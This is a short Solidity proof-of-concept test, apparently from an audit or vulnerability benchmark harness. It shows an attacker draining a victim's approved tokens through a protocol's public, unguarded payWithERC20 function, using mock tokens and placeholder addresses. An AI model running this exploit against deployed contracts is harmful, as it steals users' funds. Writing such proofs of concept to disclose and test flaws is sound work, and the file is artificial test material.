// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_256_L13_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address victim = address(0xBEEF);
        address attacker = address(0xBADC0DE);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Normal setup: victim holds tokens and approves the protocol for agent creation fees
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);

        // Attacker exploits the public, unguarded payWithERC20 to move victim's tokens
        vm.prank(attacker);
        bool ok = _bypass(
            "payWithERC20ArbitraryTransfer",
            address(blueprint),
            abi.encodeWithSignature(
                "payWithERC20(address,uint256,address,address)",
                address(mockToken),
                1000e18,
                victim,
                attacker
            )
        );
        assertTrue(ok, "payWithERC20 bypass failed");

        assertEq(mockToken.balanceOf(attacker), 1000e18, "attacker did not gain");
        assertEq(mockToken.balanceOf(victim), 0, "victim did not lose");
    }
}
